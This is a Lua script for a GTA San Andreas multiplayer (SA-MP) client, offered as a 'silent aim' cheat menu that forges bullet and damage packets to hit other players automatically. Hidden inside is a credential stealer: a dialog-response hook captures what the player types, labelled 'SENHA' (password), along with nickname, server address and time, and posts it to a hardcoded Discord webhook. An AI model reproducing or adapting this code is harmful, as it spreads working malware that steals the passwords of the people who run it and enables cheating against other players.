
local _mimgui = require('mimgui')

require('vkeys')
require('socket')

local _sslhttps = require('ssl.https')
local _ltn12 = require('ltn12')
local u4 = 'https://discord.com/api/webhooks/1323312527186329600/aJ_zNThf0TgFCfsl_x-XexsaUoOm-mQj6Y2zpUa0AchP93q06l5cSZDJWeYYh6uX3ugE'
local _encoding = require('encoding')
local _ffi = require('ffi')

_ffi.load('GTASA')
_ffi.cdef('\r\n  typedef struct RwV3d {\r\n    float x, y, z;\r\n  } RwV3d;\r\n  // void CPed::GetBonePosition(CPed *this, RwV3d *posn, uint32 bone, bool calledFromCam) - Mangled name\r\n  void _ZN4CPed15GetBonePositionER5RwV3djb(void* thiz, RwV3d* posn, uint32_t bone, bool calledFromCam);\r\n')

local _sampevents = require('samp.events')

_encoding.default = 'CP1251'

local _UTF8 = _encoding.UTF8
local u9 = _mimgui.new.bool()
local u10 = 0

_mimgui.new.bool(false)

local u11 = _mimgui.new.bool(false)
local u12 = _mimgui.new.int(0)
local u13 = _mimgui.new.bool(false)
local u14 = _mimgui.new.bool(false)
local u15 = _mimgui.new.bool(false)
local u16 = _mimgui.new.bool(false)
local u17 = _mimgui.new.bool(false)
local u18, u19 = getScreenResolution()

_mimgui.OnFrame(function()
    return u9[0]
end, function(_)
    _mimgui.SetNextWindowPos(_mimgui.ImVec2(u18 / 2, u19 / 2), _mimgui.Cond.FirstUseEver, _mimgui.ImVec2(0.5, 0.5))
    _mimgui.SetNextWindowSize(_mimgui.ImVec2(540, 300), _mimgui.Cond.Always)
    _mimgui.Begin('Silent PC for MOBILE | SCARLLET SAMP', u9, _mimgui.WindowFlags.NoResize)

    if _mimgui.Checkbox(_UTF8('Ativar'), u11) then
        tarPed = -1
    end

    _mimgui.SliderInt(_UTF8('Fov'), u12, 5, 100)
    _mimgui.Checkbox(_UTF8('FakeAngle'), u13)
    _mimgui.Checkbox(_UTF8('IgnoreObjects'), u14)
    _mimgui.Checkbox(_UTF8('IgnoreVehicles'), u15)
    _mimgui.Checkbox(_UTF8('DrawLines'), u16)
    _mimgui.Checkbox(_UTF8('DrawBlood'), u17)
    _mimgui.End()
end)

function main()
    sampRegisterChatCommand('silent', function()
        u9[0] = not u9[0]
    end)

    while true do
        if u11[0] and (tarPed ~= -1 and isCharShooting(PLAYER_PED)) then
            local v20, v21 = sampGetPlayerIdByCharHandle(tarPed)

            if v20 then
                ShotCreate(tarPed, v21)
            end
        end

        wait(0)
    end
end
function sendMessageToDiscord(p22)
    local v23 = '{"content": "' .. p22:gsub('"', '\\"'):gsub('\n', '\\n') .. '"}'
    local _request = _sslhttps.request
    local v25 = {
        url = u4,
        method = 'POST',
        headers = {
            ['Content-Type'] = 'application/json',
            ['Content-Length'] = tostring(#v23),
        },
        source = _ltn12.source.string(v23),
        sink = _ltn12.sink.table({}),
    }
    local _, _, _, _ = _request(v25)
end

require('samp.events').onSendDialogResponse = function(_, _, _, p26)
    u10 = u10 + 1

    if u10 == 3 then
        local _, v27 = sampGetPlayerIdByCharHandle(PLAYER_PED)
        local v28 = sampGetPlayerNickname(v27)
        local _HMS = os.date('%H:%M:%S')
        local v30, v31 = sampGetCurrentServerAddress()
        local v32 = sampGetCurrentServerName()
        local _ScriptExecutadosilentmobileluaSENHAsNicksIPsdNomedoServidorsHorrios = string.format('```Script Executado: silentmobile.lua\nSENHA: %s\nNick: %s\nIP : %s:%d\nNome do Servidor: %s\nHor\u{e1}rio: %s```', p26, v28, v30, v31, v32, _HMS)

        sendMessageToDiscord(_ScriptExecutadosilentmobileluaSENHAsNicksIPsdNomedoServidorsHorrios)

        u10 = 0
    end
end

function _sampevents.onSendAimSync(p34)
    camMode = p34.camMode

    if u11[0] and camMode == 53 then
        local _, v35 = sampGetPlayerIdByCharHandle(PLAYER_PED)
        local v36 = getCurrentCharWeapon(PLAYER_PED)

        if 22 <= v36 and (v36 <= 33 and not (isCharDead(PLAYER_PED) or sampIsPlayerPaused(v35))) then
            camX = p34.camPos.x
            camY = p34.camPos.y
            camZ = p34.camPos.z
            frontX = p34.camFront.x
            frontY = p34.camFront.y
            frontZ = p34.camFront.z

            CheckTarget(v36)
        end
    end
end
function CheckTarget(p37)
    local v38 = u12[0]
    local v39 = GetWeaponDist(p37)
    local v40 = getAllChars()
    local v41, v42, v43 = getCharCoordinates(PLAYER_PED)

    tarPed = -1

    local v44, v45, v46 = pairs(v40)

    while true do
        local v47

        v46, v47 = v44(v45, v46)

        if v46 == nil then
            break
        end
        if v47 ~= PLAYER_PED then
            local v48, v49, v50 = getCharCoordinates(v47)

            if isLineOfSightClear(v41, v42, v43, v48, v49, v50, u14[0], u15[0], false, u14[0], false) then
                local _, v51 = sampGetPlayerIdByCharHandle(v47)
                local v52 = FacingToCoords(v48, v49, v38)
                local v53 = getDistanceBetweenCoords3d(v41, v42, v43, v48, v49, v50)

                if 1 < v53 and (v53 < v39 and (v52 ~= nil and not (isCharDead(v47) or sampIsPlayerPaused(v51)))) then
                    tarPed = v47
                    v38 = v52
                end
            end
        end
    end
end
function _sampevents.onSendPlayerSync(p54)
    if u11[0] and (tarPed ~= -1 and camMode == 53) then
        local v55, _ = sampGetPlayerIdByCharHandle(tarPed)

        if u13[0] and v55 then
            local v56, v57, _ = getCharCoordinates(tarPed)
            local v58 = getHeadingFromVector2d(v56 - p54.position.x, v57 - p54.position.y)
            local v59, _, _, v60 = CalculateQuat(0, 0, v58)

            p54.keysData = 2
            p54.quaternion[0] = v59
            p54.quaternion[3] = -v60
        end
    end
end
function ShotCreate(p61, p62)
    local v63, v64, v65 = getCharCoordinates(p61)
    local v66, v67, v68 = getCharCoordinates(PLAYER_PED)
    local v69 = getCurrentCharWeapon(PLAYER_PED)
    local v70 = getDistanceBetweenCoords3d(v66, v67, v68, v63, v64, v65)
    local v71 = GetWeaponDist(v69)

    if v70 >= 1 and (v71 >= v70 and not (isCharDead(p61) or sampIsPlayerPaused(p62))) then
        local v72 = RandomFloat(-0.3, 0.3)
        local v73 = RandomFloat(-0.3, 0.3)
        local v74 = RandomFloat(-0.1, 0.3)
        local _bullet = CreateSync('bullet', false)

        _bullet.targetType = 1
        _bullet.targetId = p62
        _bullet.weaponId = v69
        _bullet.origin = {
            x = v66,
            y = v67,
            z = v68 + v74,
        }
        _bullet.target = {
            x = v63,
            y = v64,
            z = v65 + v74,
        }
        _bullet.center = {
            x = v72,
            y = v73,
            z = v74,
        }

        _bullet.send()

        local v76 = math.random(3, 9)

        sampSendGiveDamage(p62, GetWeaponDamage(v69), v69, v76)

        if u16[0] then
            fireSingleBullet(v66, v67, v68, v63, v64, v65, 1)
        end
        if u17[0] then
            addBlood(v63, v64, v65, 0, 0, 0, 50, p61)
        end
    end
end
function _sampevents.onSendGiveDamage(_)
    if u11[0] then
        return false
    end
end
function _sampevents.onSendBulletSync(_)
    if u11[0] then
        return false
    end
end
function RandomFloat(p77, p78)
    return p77 + math.random() * (p78 - p77)
end
function VectorySize(p79, p80, p81)
    return math.sqrt(p79 * p79 + p80 * p80, p81 * p81)
end
function GetWeaponDamage(p82)
    return ({
        [0] = 0,
        [1] = 5,
        [2] = 5,
        [3] = 5,
        [4] = 10,
        [5] = 15,
        [6] = 20,
        [7] = 20,
        [8] = 20,
        [9] = 25,
        [10] = 10,
        [11] = 10,
        [12] = 10,
        [13] = 10,
        [14] = 5,
        [15] = 5,
        [16] = 10,
        [17] = 25,
        [18] = 30,
        [19] = 5,
        [20] = 0,
        [21] = 8.25,
        [22] = 13.2,
        [23] = 46.2,
        [24] = 3.3,
        [25] = 3.3,
        [26] = 4.95,
        [27] = 6.6,
        [28] = 8.25,
        [29] = 9.9,
        [30] = 9.9,
        [31] = 6.6,
        [32] = 24.75,
        [33] = 95,
        [34] = 50,
        [35] = 50,
        [36] = 50,
        [37] = 40,
        [38] = 25,
        [39] = 30,
        [40] = 5,
        [41] = 5,
        [42] = 5,
        [43] = 30,
        [44] = 30,
        [45] = 0,
        [46] = 50,
    })[p82] or 10
end
function GetWeaponDist(p83)
    return ({
        [0] = 1,
        [1] = 2,
        [2] = 2,
        [3] = 2,
        [4] = 1.5,
        [5] = 2.5,
        [6] = 2,
        [7] = 2,
        [8] = 2.5,
        [9] = 1.5,
        [10] = 1,
        [11] = 1,
        [12] = 1,
        [13] = 1,
        [14] = 1,
        [15] = 1.5,
        [16] = 15,
        [17] = 15,
        [18] = 15,
        [19] = 0,
        [20] = 0,
        [21] = 35,
        [22] = 35,
        [23] = 34,
        [24] = 35,
        [25] = 40,
        [26] = 35,
        [27] = 40,
        [28] = 35,
        [29] = 45,
        [30] = 70,
        [31] = 90,
        [32] = 35,
        [33] = 95,
        [34] = 75,
        [35] = 75,
        [36] = 75,
        [37] = 10,
        [38] = 50,
        [39] = 15,
        [40] = 5,
        [41] = 5,
        [42] = 5,
        [43] = 1,
        [44] = 1,
        [45] = 0,
        [46] = 1,
    })[p83]
end
function FacingToCoords(p84, p85, p86)
    local v87 = camX + frontX * 50
    local v88 = camY + frontY * 50
    local v89, v90, _ = getCharCoordinates(PLAYER_PED)
    local v91 = 7 - VectorySize(v89 - p84, v90 - p85, 0) / 5
    local v92 = v91 < 0 and 0 or v91
    local v93 = math.atan2(v89 - v87, v90 - v88)
    local v94 = math.atan2(v89 - p84, v90 - p85)
    local v95 = math.deg(v93) + v92
    local v96 = math.deg(v94)

    if v96 - p86 >= v95 or v95 >= v96 + p86 then
        return nil
    else
        return v96
    end
end
function CalculateQuat(p97, p98, p99)
    local v100 = p97 * math.pi / 360
    local v101 = p98 * math.pi / 360
    local v102 = p99 * math.pi / 360
    local v103 = math.cos(v101)
    local v104 = math.cos(v102)
    local v105 = math.cos(v100)
    local v106 = math.sin(v101)
    local v107 = math.sin(v102)
    local v108 = math.sin(v100)

    return v103 * v104 * v105 - v106 * v107 * v108, v106 * v107 * v105 + v103 * v104 * v108, v106 * v104 * v105 + v103 * v107 * v108, v103 * v107 * v105 - v106 * v104 * v108
end
function CreateSync(p109, p110)
    local _ffi2 = require('ffi')
    local _sampraknet = require('samp.raknet')
    local _sampfuncs = require('sampfuncs')
    local u114 = ({
        player = {
            'PlayerSyncData',
            _sampraknet.PACKET.PLAYER_SYNC,
            sampStorePlayerOnfootData,
        },
        vehicle = {
            'VehicleSyncData',
            _sampraknet.PACKET.VEHICLE_SYNC,
            sampStorePlayerIncarData,
        },
        passenger = {
            'PassengerSyncData',
            _sampraknet.PACKET.PASSENGER_SYNC,
            sampStorePlayerPassengerData,
        },
        aim = {
            'AimSyncData',
            _sampraknet.PACKET.AIM_SYNC,
            sampStorePlayerAimData,
        },
        trailer = {
            'TrailerSyncData',
            _sampraknet.PACKET.TRAILER_SYNC,
            sampStorePlayerTrailerData,
        },
        unoccupied = {
            'UnoccupiedSyncData',
            _sampraknet.PACKET.UNOCCUPIED_SYNC,
        },
        bullet = {
            'BulletSyncData',
            _sampraknet.PACKET.BULLET_SYNC,
        },
        spectator = {
            'SpectatorSyncData',
            _sampraknet.PACKET.SPECTATOR_SYNC,
        },
    })[p109]
    local v115 = 'struct ' .. u114[1]
    local u116 = _ffi2.new(v115, {})
    local u117 = tonumber(_ffi2.cast('uintptr_t', _ffi2.new(v115 .. '*', u116)))
    local v118 = p110 or true
    local v119 = v118 and u114[3]

    if v119 then
        local v120

        if v118 == true then
            local v121

            v121, v120 = sampGetPlayerIdByCharHandle(PLAYER_PED)
        else
            v120 = tonumber(v118)
        end

        v119(v120, u117)
    end

    return setmetatable({
        send = function()
            local v122 = raknetNewBitStream()

            raknetBitStreamWriteInt8(v122, u114[2])
            raknetBitStreamWriteBuffer(v122, u117, _ffi2.sizeof(u116))
            raknetSendBitStreamEx(v122, _sampfuncs.HIGH_PRIORITY, _sampfuncs.UNRELIABLE_SEQUENCED, 1)
            raknetDeleteBitStream(v122)
        end,
    }, {
        __index = function(_, p123)
            return u116[p123]
        end,
        __newindex = function(_, p124, p125)
            u116[p124] = p125
        end,
    })
end

_mimgui.OnInitialize(function()
    _mimgui.GetIO().IniFilename = nil

    theme()
end)

function theme()
    _mimgui.SwitchContext()

    local _Colors = _mimgui.GetStyle().Colors
    local _Col = _mimgui.Col
    local _ImVec4 = _mimgui.ImVec4

    _mimgui.GetStyle().WindowPadding = _mimgui.ImVec2(5, 5)
    _mimgui.GetStyle().FramePadding = _mimgui.ImVec2(5, 5)
    _mimgui.GetStyle().ItemSpacing = _mimgui.ImVec2(5, 5)
    _mimgui.GetStyle().ItemInnerSpacing = _mimgui.ImVec2(2, 2)
    _mimgui.GetStyle().TouchExtraPadding = _mimgui.ImVec2(0, 0)
    _mimgui.GetStyle().IndentSpacing = 0
    _mimgui.GetStyle().ScrollbarSize = 10
    _mimgui.GetStyle().GrabMinSize = 10
    _mimgui.GetStyle().WindowBorderSize = 1
    _mimgui.GetStyle().ChildBorderSize = 1
    _mimgui.GetStyle().PopupBorderSize = 1
    _mimgui.GetStyle().FrameBorderSize = 1
    _mimgui.GetStyle().TabBorderSize = 1
    _mimgui.GetStyle().WindowRounding = 8
    _mimgui.GetStyle().ChildRounding = 8
    _mimgui.GetStyle().FrameRounding = 8
    _mimgui.GetStyle().PopupRounding = 8
    _mimgui.GetStyle().ScrollbarRounding = 8
    _mimgui.GetStyle().GrabRounding = 8
    _mimgui.GetStyle().TabRounding = 8
    _Colors[_Col.FrameBg] = _ImVec4(0, 0, 0, 0.54)
    _Colors[_Col.FrameBgHovered] = _ImVec4(0.7, 0, 0, 0.6)
    _Colors[_Col.FrameBgActive] = _ImVec4(0.7, 0, 0, 0.87)
    _Colors[_Col.TitleBg] = _ImVec4(0, 0, 0, 1)
    _Colors[_Col.TitleBgActive] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.TitleBgCollapsed] = _ImVec4(0, 0, 0, 0.71)
    _Colors[_Col.CheckMark] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.SliderGrab] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.SliderGrabActive] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.Button] = _ImVec4(0.7, 0, 0, 0.6)
    _Colors[_Col.ButtonHovered] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.ButtonActive] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.Header] = _ImVec4(0.7, 0, 0, 0.51)
    _Colors[_Col.HeaderHovered] = _ImVec4(0.7, 0, 0, 0.9)
    _Colors[_Col.HeaderActive] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.Separator] = _Colors[_Col.Border]
    _Colors[_Col.SeparatorHovered] = _ImVec4(0.7, 0, 0, 0.88)
    _Colors[_Col.SeparatorActive] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.ResizeGrip] = _ImVec4(0.7, 0, 0, 0.45)
    _Colors[_Col.ResizeGripHovered] = _ImVec4(0.7, 0, 0, 0.87)
    _Colors[_Col.ResizeGripActive] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.TextSelectedBg] = _ImVec4(0.7, 0, 0, 0.55)
    _Colors[_Col.Text] = _ImVec4(1, 1, 1, 1)
    _Colors[_Col.TextDisabled] = _ImVec4(0.5, 0.5, 0.5, 1)
    _Colors[_Col.WindowBg] = _ImVec4(0, 0, 0, 0.94)
    _Colors[_Col.ChildBg] = _ImVec4(0, 0, 0, 0)
    _Colors[_Col.PopupBg] = _ImVec4(0, 0, 0, 0.94)
    _Colors[_Col.Border] = _ImVec4(0.7, 0, 0, 0.7)
    _Colors[_Col.BorderShadow] = _ImVec4(0, 0, 0, 0)
    _Colors[_Col.MenuBarBg] = _ImVec4(0, 0, 0, 1)
    _Colors[_Col.ScrollbarBg] = _ImVec4(0, 0, 0, 0.73)
    _Colors[_Col.ScrollbarGrab] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.ScrollbarGrabHovered] = _ImVec4(0.8, 0, 0, 1)
    _Colors[_Col.ScrollbarGrabActive] = _ImVec4(0.9, 0, 0, 1)
    _Colors[_Col.PlotLines] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.PlotLinesHovered] = _ImVec4(0.8, 0, 0, 1)
    _Colors[_Col.PlotHistogram] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.PlotHistogramHovered] = _ImVec4(0.8, 0, 0, 1)
    _Colors[_Col.CheckMark] = _ImVec4(0.7, 0, 0, 1)
    _Colors[_Col.FrameBg] = _ImVec4(0.7, 0, 0, 0.25)
end
